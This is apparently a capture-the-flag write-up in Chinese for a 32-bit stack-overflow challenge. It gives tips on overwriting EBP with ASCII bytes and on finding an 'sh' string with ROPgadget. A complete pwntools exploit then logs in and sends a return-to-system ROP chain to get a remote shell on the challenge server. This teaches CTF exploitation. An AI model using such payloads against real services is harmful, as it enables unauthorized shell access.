- [[#exp:|exp:]]



这道题在覆盖ebp时必须得用ASCII字符，不然就不能成功getshell，这也提示以后我们还是不要用p32(0)之类的来覆盖ebp了，

此外，可以试着用

`ROPgadget --binary './d' --string "sh"`

来寻找 sh ，比如这道题就是从 fflush 这个字符串中截取后面的 sh 得到的，否则自己写 binsh 很麻烦还容易 brokenPIPE


# exp:

```python
from pwn import *
from LibcSearcher import *

context.arch = 'i386'
context.os = 'linux'
context.log_level = 'debug'

p=remote("cdad5ca903775181ad560abf.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="cdad5ca903775181ad560abf.tcp-ctf2.dasctf.com")
# p=process('./d')
e = ELF('./d')

p.recvuntil(b'Please input admin password:')
p.sendline(b'administrator')
p.recvuntil(b'0.Exit\n:')

p.sendline(b'1')
p.recvuntil('info:')
payload=cyclic(0x48)+b'aaaa'+p32(0x80484D0)+p32(0x08048722)+p32(0x080482ea)
p.sendline(payload)
p.recvuntil(b'0.Exit\n:')
p.sendline(b'4')

p.interactive()

```

